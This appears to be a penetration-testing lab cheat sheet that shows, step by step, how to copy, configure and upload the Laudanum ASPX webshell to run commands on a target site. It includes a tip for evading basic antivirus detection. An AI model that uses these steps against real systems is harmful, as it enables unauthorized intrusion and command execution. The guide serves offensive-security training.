# Laudanum Webshell 

## Simple Placeholder Guide

* `<TARGET_IP>` : Target machine IP (example: `10.129.201.97`).
* `<DOMAIN>` : Website domain name (example: `status.inlanefreight.local`).
* `<ATTACK_IP>` : Your VPN IP (`tun0`) (example: `10.10.14.12`).
* `<SHELL_FILE>` : Name of the copied shell file (example: `demo.aspx`).

---

## 1. Add Target Domain to `/etc/hosts`
* **Use Case:** Map the target IP to the website domain name so your browser can open it.
* **Command:**
  ```bash
  echo "<TARGET_IP> <DOMAIN>" | sudo tee -a /etc/hosts
  ```
* **Example:**
  ```bash
  echo "10.129.201.97 status.inlanefreight.local" | sudo tee -a /etc/hosts
  ```

---

## 2. Check Available Laudanum Shells
* **Use Case:** See all ready-made web shells (ASP, ASPX, PHP, JSP) stored on Kali/Parrot.
* **Command:**
  ```bash
  ls -la /usr/share/laudanum/
  ```
* **Example:**
  ```bash
  ls -la /usr/share/laudanum/
  ```

---

## 3. Copy the Webshell File
* **Use Case:** Copy the needed Laudanum shell (here `shell.aspx`) to your working folder so you can edit it safely.
* **Command:**
  ```bash
  cp /usr/share/laudanum/aspx/shell.aspx <SHELL_FILE>
  ```
* **Example:**
  ```bash
  cp /usr/share/laudanum/aspx/shell.aspx /home/tester/demo.aspx
  ```

---

## 4. Edit the Webshell (Add Your IP)
* **Use Case:** Add your `<ATTACK_IP>` to the `allowedIps` list (around **Line 59** in `shell.aspx`) so only you can access it. *(Tip: Remove ASCII art/comments to avoid basic AV detection.)*
* **Command:**
  ```bash
  nano <SHELL_FILE>
  ```
* **Example:**
  ```bash
  nano /home/tester/demo.aspx
  # Find allowedIps and add your IP: "10.10.14.12"
  ```

---

## 5. Upload and Open the Webshell in Browser
* **Use Case:** Upload your edited shell on the website upload form, then open the uploaded URL to run OS commands (like `systeminfo`).
* **URL Format:**
  ```text
  http://<DOMAIN>/files/<SHELL_FILE>
  ```
* **Example:**
  ```text
  [http://status.inlanefreight.local/files/demo.aspx](http://status.inlanefreight.local/files/demo.aspx)
  # Inside the "cmd /c" box, type: systeminfo
  ```
